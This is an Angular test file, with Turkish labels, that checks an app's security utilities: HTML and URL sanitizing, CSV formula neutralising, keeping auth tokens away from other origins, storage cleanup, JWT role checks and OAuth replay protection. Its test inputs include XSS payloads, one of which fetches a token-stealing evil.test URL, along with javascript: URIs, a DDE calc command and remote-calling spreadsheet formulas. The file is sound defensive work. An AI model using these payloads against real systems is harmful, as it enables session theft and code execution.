import { TestBed } from '@angular/core/testing';
import { HttpClient, provideHttpClient, withInterceptors } from '@angular/common/http';
import { HttpTestingController, provideHttpClientTesting } from '@angular/common/http/testing';
import { Router } from '@angular/router';
import { firstValueFrom } from 'rxjs';
import {
    buildSafeCsv,
    constantTimeEqual,
    escapeHtml,
    extractJwtRole,
    isSafeBackupKey,
    isSameApiOrigin,
    isSensitiveTenantStorageKey,
    isStrongPassword,
    sanitizeCsvCell,
    sanitizeCsvDocument,
    sanitizeHtmlFragment,
    sanitizeUrl
} from './security.util';
import { authInterceptor } from '../interceptors/auth.interceptor';
import { AuthService } from '../services/auth.service';
import { SocialAuthService } from '../services/social-auth.service';
import { adminGuard } from '../guards/admin.guard';

describe('Multifo Güvenlik & Veri Sızıntısı Koruma Testleri', () => {
    beforeEach(() => {
        localStorage.clear();
    });

    it('escapeHtml encodes XSS script and attribute payloads safely', () => {
        const malicious = `<script>alert("xss")</script><img src=x onerror='steal()'>`;
        const escaped = escapeHtml(malicious);
        expect(escaped).not.toContain('<script>');
        expect(escaped).not.toContain('<img');
        expect(escaped).toContain('&lt;script&gt;');
        expect(escaped).toContain('&quot;xss&quot;');
        expect(escaped).toContain('&#39;steal()&#39;');
    });

    it('sanitizeHtmlFragment strips scripts, iframes, event handlers, and javascript: URIs while preserving email layout', () => {
        const dirty = `
            <p style="color:#333">Merhaba</p>
            <script>fetch('https://evil.test?t=' + localStorage.multifo_token)</script>
            <iframe src="https://evil.test"></iframe>
            <img src="logo.png" onerror="alert(1)" />
            <a href="javascript:alert(2)">Tıkla</a>
            <a href="https://multifo.example.com">Güvenli Link</a>
        `;
        const clean = sanitizeHtmlFragment(dirty);
        expect(clean).toContain('<p style="color:#333">Merhaba</p>');
        expect(clean).toContain('https://multifo.example.com');
        expect(clean.toLowerCase()).not.toContain('<script');
        expect(clean.toLowerCase()).not.toContain('<iframe');
        expect(clean.toLowerCase()).not.toContain('onerror');
        expect(clean.toLowerCase()).not.toContain('javascript:');
    });

    it('sanitizeUrl allows only http/https and safe relative paths', () => {
        expect(sanitizeUrl('https://cdn.example.com/proof.png')).toBe('https://cdn.example.com/proof.png');
        expect(sanitizeUrl('http://localhost:5058/uploads/1.jpg')).toBe('http://localhost:5058/uploads/1.jpg');
        expect(sanitizeUrl('/uploads/receipt-1.pdf')).toBe('/uploads/receipt-1.pdf');
        expect(sanitizeUrl('javascript:alert(1)')).toBe('#');
        expect(sanitizeUrl('vbscript:msgbox(1)')).toBe('#');
        expect(sanitizeUrl('data:text/html,<script>alert(1)</script>')).toBe('#');
        expect(sanitizeUrl('//evil.example.com/phish')).toBe('#');
        expect(sanitizeUrl('')).toBe('#');
    });

    it('CSV formula injection neutralizes DDE/formula triggers while keeping pure negative numbers intact', () => {
        expect(sanitizeCsvCell(`=CMD|' /C calc'!A0`)).toBe(`"'=CMD|' /C calc'!A0"`);
        expect(sanitizeCsvCell('+SUM(A1:A5)')).toBe(`"'+SUM(A1:A5)"`);
        expect(sanitizeCsvCell('-1+1')).toBe(`"'-1+1"`);
        expect(sanitizeCsvCell('@HYPERLINK("http://evil.test")')).toBe(`"'@HYPERLINK(""http://evil.test"")"`);
        expect(sanitizeCsvCell('\t=2+2')).toBe(`"'\t=2+2"`);
        expect(sanitizeCsvCell(-1250.5)).toBe(`"-1250.5"`);
        expect(sanitizeCsvCell('-4500.00')).toBe(`"-4500.00"`);

        const csv = buildSafeCsv(['Müşteri', 'Tutar'], [['=2+2', -500]]);
        expect(csv.startsWith('\uFEFF')).toBe(true);
        expect(csv).toContain(`"'=2+2";"-500"`);

        const doc = sanitizeCsvDocument('Ad;Not\nCari;=IMPORTXML("http://evil.test")');
        expect(doc).toContain(`"'=IMPORTXML(""http://evil.test"")"`);
    });

    it('isSameApiOrigin and authInterceptor block Bearer token leakage to third-party origins', async () => {
        expect(isSameApiOrigin('/api/products', '')).toBe(true);
        expect(isSameApiOrigin('https://api.multifo.com.tr/api/orders', 'https://api.multifo.com.tr')).toBe(true);
        expect(isSameApiOrigin('https://thirdparty.example.com/webhook', 'https://api.multifo.com.tr')).toBe(false);
        expect(isSameApiOrigin('https://thirdparty.example.com/webhook', '')).toBe(false);
        expect(isSameApiOrigin('//evil.example.com/api', '')).toBe(false);

        TestBed.configureTestingModule({
            providers: [
                provideHttpClient(withInterceptors([authInterceptor])),
                provideHttpClientTesting(),
                { provide: AuthService, useValue: { getToken: () => 'super-secret-jwt-token' } }
            ]
        });

        const http = TestBed.inject(HttpClient);
        const httpMock = TestBed.inject(HttpTestingController);

        const internalReq = firstValueFrom(http.get('/api/products'));
        const req1 = httpMock.expectOne('/api/products');
        expect(req1.request.headers.get('Authorization')).toBe('Bearer super-secret-jwt-token');
        req1.flush([]);
        await internalReq;

        const externalReq = firstValueFrom(http.get('https://external-analytics.example.com/ping'));
        const req2 = httpMock.expectOne('https://external-analytics.example.com/ping');
        expect(req2.request.headers.has('Authorization')).toBe(false);
        req2.flush({ ok: true });
        await externalReq;

        httpMock.verify();
    });

    it('Backup filter and logout cleanup prevent credential and cross-tenant localStorage leakage', () => {
        expect(isSafeBackupKey('multifo_waybills_v1')).toBe(true);
        expect(isSafeBackupKey('multifo_token')).toBe(false);
        expect(isSafeBackupKey('multifo_refresh_token')).toBe(false);
        expect(isSafeBackupKey('multifo_user')).toBe(false);
        expect(isSafeBackupKey('multifo_oauth_state')).toBe(false);

        expect(isSensitiveTenantStorageKey('multifo_waybills_v1')).toBe(true);
        expect(isSensitiveTenantStorageKey('multifo_theme')).toBe(false);

        TestBed.configureTestingModule({
            providers: [
                provideHttpClient(),
                provideHttpClientTesting(),
                { provide: Router, useValue: { navigate: () => Promise.resolve(true) } }
            ]
        });
        const auth = TestBed.inject(AuthService);

        localStorage.setItem('multifo_theme', 'dark');
        localStorage.setItem('multifo_token', 'jwt-123');
        localStorage.setItem('multifo_refresh_token', 'ref-123');
        localStorage.setItem('multifo_user', JSON.stringify({ userName: 'ali', role: 'User' }));
        localStorage.setItem('multifo_waybills_v1', JSON.stringify([{ id: 'wb-1' }]));
        localStorage.setItem('multifo_credit_risk_v1', JSON.stringify([{ id: 'cr-1' }]));

        auth.clearAuth();

        expect(localStorage.getItem('multifo_token')).toBeNull();
        expect(localStorage.getItem('multifo_refresh_token')).toBeNull();
        expect(localStorage.getItem('multifo_user')).toBeNull();
        expect(localStorage.getItem('multifo_waybills_v1')).toBeNull();
        expect(localStorage.getItem('multifo_credit_risk_v1')).toBeNull();
        expect(localStorage.getItem('multifo_theme')).toBe('dark');
    });

    it('adminGuard rejects expired sessions and non-admin users', () => {
        const navigated: unknown[][] = [];
        const mockAuth = {
            isAuthenticated: () => false,
            currentUser: () => ({ userName: 'stale-admin', role: 'Admin' })
        };

        TestBed.configureTestingModule({
            providers: [
                { provide: AuthService, useValue: mockAuth },
                { provide: Router, useValue: { navigate: (cmd: unknown[]) => { navigated.push(cmd); return Promise.resolve(true); } } }
            ]
        });

        const allowedExpired = TestBed.runInInjectionContext(() => adminGuard({} as any, {} as any));
        expect(allowedExpired).toBe(false);
        expect(navigated[0]).toEqual(['/auth/login']);

        mockAuth.isAuthenticated = () => true;
        mockAuth.currentUser = () => ({ userName: 'normal-user', role: 'User' });
        const allowedUser = TestBed.runInInjectionContext(() => adminGuard({} as any, {} as any));
        expect(allowedUser).toBe(false);
        expect(navigated[1]).toEqual(['/dashboard']);

        mockAuth.currentUser = () => ({ userName: 'super', role: 'SuperAdmin' });
        const allowedAdmin = TestBed.runInInjectionContext(() => adminGuard({} as any, {} as any));
        expect(allowedAdmin).toBe(true);
    });

    it('AuthService blocks localStorage role tampering by deriving authoritative role from JWT claims', () => {
        const header = btoa(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
        const payload = btoa(JSON.stringify({
            sub: 'u-1',
            role: 'User',
            exp: Math.floor(Date.now() / 1000) + 3600
        }));
        const jwt = `${header}.${payload}.fakesig`;

        expect(extractJwtRole(jwt)).toBe('User');

        // Saldırgan localStorage['multifo_user'] içindeki rolü SuperAdmin olarak değiştiriyor
        localStorage.setItem('multifo_token', jwt);
        localStorage.setItem('multifo_user', JSON.stringify({
            userName: 'attacker',
            role: 'SuperAdmin',
            isPlatformAdmin: true,
            accessTokenExpiresAtUtc: new Date(Date.now() + 3600_000).toISOString()
        }));

        TestBed.configureTestingModule({
            providers: [
                provideHttpClient(),
                provideHttpClientTesting(),
                { provide: Router, useValue: { navigate: () => Promise.resolve(true) } }
            ]
        });
        const auth = TestBed.inject(AuthService);

        expect(auth.currentUser()?.role).toBe('User');
        expect(auth.isPlatformAdmin()).toBe(false);
    });

    it('SocialAuthService enforces OAuth state TTL, constant-time match, and single-use anti-replay', () => {
        sessionStorage.clear();
        expect(constantTimeEqual('abc123', 'abc123')).toBe(true);
        expect(constantTimeEqual('abc123', 'abc124')).toBe(false);
        expect(constantTimeEqual('', '')).toBe(false);

        const social = new SocialAuthService();
        // Geçerli taze state
        sessionStorage.setItem('oauth_state', 'state-xyz-123');
        sessionStorage.setItem('oauth_state_ts', String(Date.now()));
        sessionStorage.setItem('oauth_provider', 'google');
        sessionStorage.setItem('oauth_code_verifier', 'verifier-1');

        const first = social.consumeCallback('code-1', 'state-xyz-123');
        expect(first?.provider).toBe('google');
        // İkinci kez aynı state kullanılırsa (replay) reddedilir
        expect(social.consumeCallback('code-1', 'state-xyz-123')).toBeNull();

        // 15 dakika önce oluşturulmuş süresi dolmuş state reddedilir
        sessionStorage.setItem('oauth_state', 'old-state');
        sessionStorage.setItem('oauth_state_ts', String(Date.now() - 15 * 60 * 1000));
        sessionStorage.setItem('oauth_provider', 'github');
        expect(social.consumeCallback('code-2', 'old-state')).toBeNull();
    });

    it('isStrongPassword enforces OWASP minimum length and mixed character classes', () => {
        expect(isStrongPassword('123456')).toBe(false);
        expect(isStrongPassword('alllowercase1')).toBe(false);
        expect(isStrongPassword('ALLUPPERCASE1')).toBe(false);
        expect(isStrongPassword('NoDigitsHere')).toBe(false);
        expect(isStrongPassword('Short1A')).toBe(false);
        expect(isStrongPassword('Multifo2026!')).toBe(true);
    });
});
